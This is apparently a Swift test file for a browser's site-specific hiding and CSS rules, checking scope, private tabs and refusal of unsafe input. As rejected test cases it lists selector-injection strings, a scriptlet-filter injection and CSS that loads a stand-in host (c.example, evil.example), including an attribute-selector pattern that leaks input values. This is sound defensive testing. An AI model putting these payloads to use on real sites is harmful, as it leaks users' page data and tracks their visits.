import BrowserCore
import Foundation
import JavaScriptCore
import Testing

/// Hidden elements and site CSS are the user's own rules: they must reach the site they were made on and its
/// subdomains, never another site, survive within their share, and a selector must not be able to smuggle in
/// a rule of its own.
@Suite struct SiteStyleRulesTests {
    @Test("A rule covers its site and subdomains only")
    func scope() {
        var rules = SiteStyleRules()
        #expect(rules.add(SiteStyleRule(site: "example.com", kind: .hide, text: ".ad")) == .added)
        let sheet = rules.styleSheetRules(for: URL(string: "https://www.example.com/a"))
        #expect(sheet == [".ad { display: none !important; }"])
        #expect(rules.styleSheetRules(for: URL(string: "https://news.example.com/")).count == 1)
        #expect(rules.styleSheetRules(for: URL(string: "https://notexample.com/")).isEmpty)
    }

    /// WebKit gets the rules as user style sheets, out of the page's DOM. Each must reach only the
    /// documents of its own site (WebKit matches its patterns against each document's address),
    /// the hiding at the user level so the page's own `!important` cannot show the element again,
    /// the user's CSS at the author level so it cascades as page CSS did.
    @Test("Each site's rules become its own style sheets, gated to the site and its subdomains")
    func styleSheets() throws {
        var rules = SiteStyleRules()
        #expect(rules.add(SiteStyleRule(site: "example.com", kind: .hide, text: ".ad")) == .added)
        #expect(rules.add(SiteStyleRule(site: "example.com", kind: .hide, text: "#popup")) == .added)
        #expect(rules.setCSS("p { margin: 0 }", for: "example.com") == .saved)
        #expect(rules.add(SiteStyleRule(site: "other.test", kind: .hide, text: "div.banner")) == .added)
        let sheets = SiteStyleRules.styleSheets(rules.rules)
        #expect(sheets.count == 3)
        let other = try #require(sheets.first)
        #expect(other.patterns == ["*://other.test/*", "*://*.other.test/*"])
        #expect(other.level == .user && other.source == "div.banner { display: none !important; }")
        let hidden = try #require(sheets.first { $0.level == .user && $0.patterns.first == "*://example.com/*" })
        #expect(hidden.source.contains(".ad { display: none !important; }"))
        #expect(hidden.source.contains("#popup { display: none !important; }"))
        #expect(!hidden.source.contains("margin"), "the user's CSS is not raised to the user level")
        let css = try #require(sheets.first { $0.level == .author })
        #expect(css.source == "p { margin: 0 }" && css.patterns == hidden.patterns)
        #expect(SiteStyleRules.styleSheets([]).isEmpty)
    }

    /// A pattern is made of the site's text, so a stored site that is not one (a backup file
    /// written by hand) must not become a pattern that matches other sites.
    @Test("A stored site that is not a host gets no style sheet")
    func styleSheetForBadSite() throws {
        let stored = [
            SiteStyleRule(site: "*", kind: .hide, text: "div.ad"),
            SiteStyleRule(site: "evil.example/*", kind: .css, text: "body { display: none }"),
            SiteStyleRule(site: "a.test", kind: .hide, text: "div.ad"),
        ]
        let rules = try JSONDecoder().decode(SiteStyleRules.self, from: JSONEncoder().encode(["rules": stored]))
        let sheets = SiteStyleRules.styleSheets(rules.rules)
        #expect(sheets.map(\.patterns) == [["*://a.test/*", "*://*.a.test/*"]])
        #expect(PageStyleSheet.patterns(forSite: "") == [])
    }

    /// In a private tab the sheets hold what was hidden there, and not the saved rules it showed
    /// again; normal tabs keep the saved rules.
    @Test("A private tab's sheets follow its own choices")
    func privateSheets() {
        var saved = SiteStyleRules()
        #expect(saved.add(SiteStyleRule(site: "a.test", kind: .hide, text: "#saved")) == .added)
        var choices = PrivateSiteChoices()
        #expect(choices.hide(SiteStyleRule(site: "b.test", kind: .hide, text: "#private")) == .added)
        choices.showHiddenElements(for: URL(string: "https://a.test/"), saved: saved)
        let privately = SiteStyleRules.styleSheets(choices.allRules(saved: saved, isPrivate: true))
        #expect(privately.map(\.source) == ["#private { display: none !important; }"])
        let normally = SiteStyleRules.styleSheets(choices.allRules(saved: saved, isPrivate: false))
        #expect(normally.map(\.source) == ["#saved { display: none !important; }"])
    }

    @Test("Duplicates, empty rules and selectors that close their block are refused")
    func refusals() {
        var rules = SiteStyleRules()
        #expect(rules.add(SiteStyleRule(site: "a.test", kind: .hide, text: " #x ")) == .added)
        #expect(rules.add(SiteStyleRule(site: "a.test", kind: .hide, text: "#x")) == .exists)
        #expect(rules.add(SiteStyleRule(site: "a.test", kind: .hide, text: "  ")) == .invalid)
        #expect(rules.add(SiteStyleRule(site: "a.test", kind: .hide, text: "a} body {display:none")) == .invalid)
        #expect(rules.add(SiteStyleRule(site: "a.test", kind: .css, text: "body { color: red }")) == .added)
        #expect(rules.rules.first?.filterSyntax == "a.test { body { color: red } }")
        #expect(rules.rules.last?.filterSyntax == "a.test###x")
    }

    @Test("Past the share a new rule is refused and nothing the user added goes")
    func share() throws {
        var rules = SiteStyleRules()
        var added = 0
        while rules.add(SiteStyleRule(site: "site\(added).test", kind: .hide, text: "div.banner-\(added)")) == .added {
            added += 1
        }
        #expect(added > 10)
        #expect(rules.rules.count == added)
        #expect(try JSONEncoder().encode(rules.rules).count <= DefaultsBudget.siteRules.maxBytes)
        #expect(rules.add(SiteStyleRule(site: "one-more.test", kind: .hide, text: ".x")) == .full)
    }

    @Test("The picker's scripts compile, and its answer decodes")
    func picker() throws {
        let context = try #require(JSContext())
        for script in [
            ElementPicker.point(x: 10, y: 20), ElementPicker.parent, ElementPicker.child, ElementPicker.selection,
            ElementPicker.stop,
        ] {
            context.exception = nil
            context.evaluateScript("(function () { return function () {\n" + script + "\n}; })()")
            #expect(context.exception == nil, "\(context.exception?.toString() ?? "")")
        }
        // The picker never writes an attribute selector, so a hidden element with one is refused
        // on purpose: quotes and brackets are where a selector hides a second meaning. Attribute
        // selectors stay available where the user writes rules: My Filters and the site's CSS.
        #expect(!ElementPicker.isSelector("a[href*=\"ad\"]"))
        #expect(ElementPicker.isSelector("div.ad > p:nth-of-type(2)"))
        let answer = ##"{"selector":"#ad","count":1,"label":"div","width":3}"##
        let selection = try #require(ElementPicker.Selection(json: answer))
        #expect(selection.selector == "#ad")
        #expect(ElementPicker.Selection(json: #"{"selector":"","count":0,"label":""}"#) == nil)
    }

    // uBlock Origin's GHSA-cmqw-9r2w-6wv2: a page got a second filter into the line its element
    // picker wrote. Here the page writes the tag, id and classes the selector is made of, and in a
    // WebKit without the client world it could write the whole answer.

    @Test(
        "What the picker writes passes: ids, classes, escapes, nth-of-type, six parts",
        arguments: [
            "#ad", "div", "div.banner.wide", ".ad", "li:nth-of-type(12)", "main > div.ad > p:nth-of-type(2)",
            ##"#a\a example\.com\#\#body"##, #"x\,\*"#, #"\31 23"#, #"div.\{\}"#, "div.çerez-ılan",
            #"a > b > c > d > e > f"#,
            #"div.a\ b"#, #"#\-"#,
        ])
    func selectorsThePickerWrites(_ selector: String) {
        #expect(ElementPicker.isSelector(selector))
        var rules = SiteStyleRules()
        #expect(rules.add(SiteStyleRule(site: "a.test", kind: .hide, text: selector)) == .added)
        #expect(
            rules.styleSheetRules(for: URL(string: "https://a.test/")) == ["\(selector) { display: none !important; }"])
    }

    @Test(
        "A selector that would be a second selector, rule, filter or line is refused",
        arguments: [
            "x,*", "div, html", "a} body {display:none", "a{}", "@import url(//evil.example/x.css);a", "a;b",
            "div\n##body", "div\nexample.com#%#//scriptlet('trusted-click-element', '#x')", "div\r.a", "div\u{2028}.a",
            "div\u{85}.a", "div\u{c}.a", "div\t.a", "a\u{0}b", "div ##+js(alert)", "example.com##.ad", "#@#.ad",
            #"a[href*="ad"]"#, "a:has(b)", "a:not(*)", "*", "a b", "a + b", "a >b", "a > ", " > a", "a >  > b", "#a.b",
            "div.", "div..a", "div:nth-of-type(2n)", "div:nth-of-type(1) x", "div:nth-of-type(1234567)", #"div\"#,
            "div\\\n.a", "div/**/", "a\u{200b}b", "a\u{202e}b", "a > b > c > d > e > f > g",
            String(repeating: "a", count: 1_001), "",
        ])
    func selectorsRefused(_ selector: String) throws {
        #expect(!ElementPicker.isSelector(selector))
        var rules = SiteStyleRules()
        #expect(rules.add(SiteStyleRule(site: "a.test", kind: .hide, text: selector)) == .invalid)
        // The picker's answer is refused whole: no question is asked about it.
        let answer = String(
            decoding: try JSONEncoder().encode(ElementPicker.Selection(selector: selector, count: 1, label: "div")),
            as: UTF8.self)
        #expect(ElementPicker.Selection(json: answer) == nil)
    }

    @Test("A stored rule that is not one selector reaches no style sheet (a restore, a rule kept before the check)")
    func storedRuleNotInjected() throws {
        let stored = [
            SiteStyleRule(site: "a.test", kind: .hide, text: "@import url(//evil.example/x.css);\na"),
            SiteStyleRule(site: "a.test", kind: .hide, text: "x,*"),
            SiteStyleRule(site: "a.test", kind: .hide, text: "div.ad"),
        ]
        let rules = try JSONDecoder().decode(SiteStyleRules.self, from: JSONEncoder().encode(["rules": stored]))
        #expect(rules.rules.count == 3)
        let page = URL(string: "https://a.test/")
        #expect(rules.styleSheetRules(for: page) == ["div.ad { display: none !important; }"])
        let sheets = SiteStyleRules.styleSheets(rules.rules(for: page))
        #expect(sheets.map(\.source) == ["div.ad { display: none !important; }"])
    }

    // A paired phone saved CSS with a url() for a site, with no question on the TV: every visit
    // to the site, private tabs too, then told the address's owner, and attribute selectors told
    // parts of the page (docs/bugs/2026-12-03-site-css-loads-addresses.md).
    static let loading = [
        "html { background: url(https://c.example/seen) }",
        "html { background: URL(https://c.example/seen) }",
        #"html { background: \75 rl(https://c.example/seen) }"#,
        #"html { background: u\72 l(https://c.example/seen) }"#,
        #"html { background: u\000072 l(https://c.example/seen) }"#,
        #"input[value^="a"] { background-image: image-set("https://c.example/a" 1x) }"#,
        #"p { background: -WEBKIT-image-set("https://c.example/p" 1x) }"#,
        #"p { background: image("https://c.example/p") }"#,
        #"p { background: src("https://c.example/p") }"#,
        #"@import "https://c.example/x.css"; p { color: red }"#,
        #"@IMPORT url(//c.example/x.css);"#,
        #"@\69mport "https://c.example/x.css";"#,
        "@font-face { font-family: x; src: url(//c.example/f.woff) }",
    ]

    @Test("Site CSS that loads an address is refused, from the TV's field and from the phone", arguments: loading)
    func cssThatLoadsIsRefused(css: String) {
        #expect(SiteStyleRules.loadsAddress(css))
        var rules = SiteStyleRules()
        #expect(rules.add(SiteStyleRule(site: "a.example", kind: .css, text: css)) == .loadsAddress)
        #expect(rules.setCSS("p { margin: 0 }", for: "a.example") == .saved)
        // The phone's save changes nothing: the site keeps the CSS it had.
        #expect(rules.setCSS(css, for: "a.example") == .loadsAddress)
        #expect(rules.rules.map(\.text) == ["p { margin: 0 }"])
    }

    @Test("Plain site CSS still saves; a loading name in a string or a comment is refused too")
    func plainCSSPasses() {
        for css in [
            "p { margin: 0 }", ".banner { display: none !important }", "a::after { content: \"→\" }",
            "body { background: linear-gradient(#000, #111) }", "@font-face { font-family: x; src: local(x) }",
            // A function whose name only starts like one calls nothing.
            #"p { background: urlx(a) }"#,
        ] {
            #expect(!SiteStyleRules.loadsAddress(css), "\(css)")
        }
        // Never loads, but is refused: the check reads no strings or comments.
        #expect(SiteStyleRules.loadsAddress(#"a[href*="url(x)"] { color: red }"#))
        #expect(SiteStyleRules.loadsAddress("/* see url(x) */ p { color: red }"))
    }

    @Test("Stored CSS that loads an address reaches no style sheet (kept before the check, restored, synced)")
    func storedCSSThatLoadsIsLeftOut() throws {
        let stored = [
            SiteStyleRule(site: "a.example", kind: .css, text: "html { background: url(https://c.example/seen) }"),
            SiteStyleRule(site: "a.example", kind: .css, text: "#styled { color: rgb(1, 2, 3) }"),
            SiteStyleRule(site: "a.example", kind: .hide, text: "div.ad"),
        ]
        let rules = try JSONDecoder().decode(SiteStyleRules.self, from: JSONEncoder().encode(["rules": stored]))
        // Kept as it was, so Settings and the phone still show it and the user can change it.
        #expect(rules.rules.count == 3)
        let page = URL(string: "https://a.example/")
        #expect(
            rules.styleSheetRules(for: page) == [
                "#styled { color: rgb(1, 2, 3) }", "div.ad { display: none !important; }",
            ])
        let sheets = SiteStyleRules.styleSheets(rules.rules(for: page))
        #expect(sheets.map(\.source) == ["div.ad { display: none !important; }", "#styled { color: rgb(1, 2, 3) }"])
        #expect(!sheets.contains { $0.source.contains("c.example") })
    }

    @Test("The label in the question is one short line, whatever the page's text")
    func labelIsOneShortLine() throws {
        let label = "div “x”\n\nIt will stay hidden on good.example\u{2028}" + String(repeating: "y", count: 500)
        let answer = String(
            decoding: try JSONEncoder().encode(ElementPicker.Selection(selector: "#ad", count: 1, label: label)),
            as: UTF8.self)
        let selection = try #require(ElementPicker.Selection(json: answer))
        #expect(selection.label.count == 100)
        #expect(!selection.label.contains { $0.isNewline })
    }

    @Test("A rule is for the site of the document the picker read, never the site a navigation is heading to")
    func ruleIsForThePickedDocumentsSite() {
        let picked = ElementPicker.Selection(
            selector: "main", count: 1, label: "main", page: "https://www.evil.example/a")
        #expect(picked.site(inTabAt: URL(string: "https://evil.example/b")) == "evil.example")
        // The page under the picker started a load of another site: the tab's address is already
        // that site's, the document is still the page's.
        #expect(picked.site(inTabAt: URL(string: "https://bank.example:81/")) == nil)
        #expect(picked.site(inTabAt: URL(string: "https://sub.evil.example/")) == nil)
        #expect(picked.site(inTabAt: nil) == nil)
        // An answer that does not say which document it read (an older script, a forged one).
        #expect(
            ElementPicker.Selection(selector: "main", count: 1, label: "main").site(
                inTabAt: URL(string: "https://evil.example/")) == nil)
        #expect(
            ElementPicker.Selection(selector: "main", count: 1, label: "main", page: "about:blank")
                .site(inTabAt: URL(string: "https://evil.example/")) == nil)
        #expect(ElementPicker.selection.contains("page: location.href"))
    }

    @Test("The picker's script escapes the tag and reads names through the prototype")
    func scriptReadsNamesSafely() {
        let script = ElementPicker.selection
        // A tag is the page's text as much as a class: `<x,*>` must not become the selector `x,*`.
        #expect(script.contains("tag = P.cssEscape(name.toLowerCase())"))
        // A form control named `tagName` or `id` replaces the property on its form.
        #expect(!script.contains("el.tagName"))
        #expect(!script.contains("el.id"))
        #expect(!script.contains("el.classList"))
        #expect(!script.contains(".parentElement"))
        for read in ["el.ownerDocument", "el.getRootNode", "el.isConnected", "el.getBoundingClientRect"] {
            #expect(!script.contains(read), "\(read)")
        }
    }
}
